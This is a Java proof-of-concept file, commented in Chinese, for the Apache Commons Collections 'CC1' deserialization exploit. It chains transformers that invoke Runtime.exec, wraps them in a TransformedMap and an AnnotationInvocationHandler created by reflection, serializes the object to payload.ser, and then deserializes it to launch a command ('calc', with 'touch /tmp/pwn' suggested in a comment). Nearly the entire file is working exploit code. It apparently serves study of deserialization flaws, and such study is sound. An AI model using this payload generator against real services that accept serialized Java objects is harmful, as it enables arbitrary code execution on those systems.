package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.*;
import java.lang.reflect.Constructor;
import java.util.HashMap;
import java.util.Map;

public class CC1{

    public static void main(String[] args) throws Exception {
        // ========== 1. 构造命令执行的 Transformer 链 ==========
        // Windows 弹出计算器，Linux/macOS 可改为 "gnome-calculator" 或 "touch /tmp/pwn"
        String[] execCmd = {"calc"};
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",
                        new Class[]{String.class, Class[].class},
                        new Object[]{"getRuntime", new Class[0]}),
                new InvokerTransformer("invoke",
                        new Class[]{Object.class, Object[].class},
                        new Object[]{null, new Object[0]}),
                new InvokerTransformer("exec",
                        new Class[]{String[].class},
                        new Object[]{execCmd})
        };
        Transformer chain = new ChainedTransformer(transformers);

        // ========== 2. 创建 HashMap 并放入一个键值对 ==========
        // 键必须与所选注解的属性名一致（这里用 @Retention 的 "value"）
        Map<String, Object> innerMap = new HashMap<>();
        innerMap.put("value", "trigger");   // 值可任意，类型故意不匹配以触发 setValue

        // ========== 3. 用 TransformedMap 装饰 HashMap ==========
        // keyTransformer 用 ConstantTransformer(null) 直接返回 null，不影响值转换
        Transformer nullTransformer = ConstantTransformer.getInstance(null);
        Map<String, Object> transformedMap = TransformedMap.decorate(innerMap, nullTransformer, chain);

        // ========== 4. 反射创建 AnnotationInvocationHandler 包裹 TransformedMap ==========
        Class<?> clazz = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor<?> ctor = clazz.getDeclaredConstructor(Class.class, Map.class);
        ctor.setAccessible(true);
        // 第一个参数是注解类型，必须带有成员变量，例如 @Retention
        Object handler = ctor.newInstance(java.lang.annotation.Retention.class, transformedMap);

        // ========== 5. 序列化 ==========
        FileOutputStream fos = new FileOutputStream("payload.ser");
        ObjectOutputStream oos = new ObjectOutputStream(fos);
        oos.writeObject(handler);
        oos.close();
        System.out.println("[+] payload.ser 已生成（TransformedMap 链）");

        // ========== 6. 本地反序列化触发验证 ==========
        System.out.println("[*] 开始反序列化，即将执行命令...");
        FileInputStream fis = new FileInputStream("payload.ser");
        ObjectInputStream ois = new ObjectInputStream(fis);
        ois.readObject();   // 触发漏洞
        ois.close();
        System.out.println("[+] 反序列化完成");
    }
}
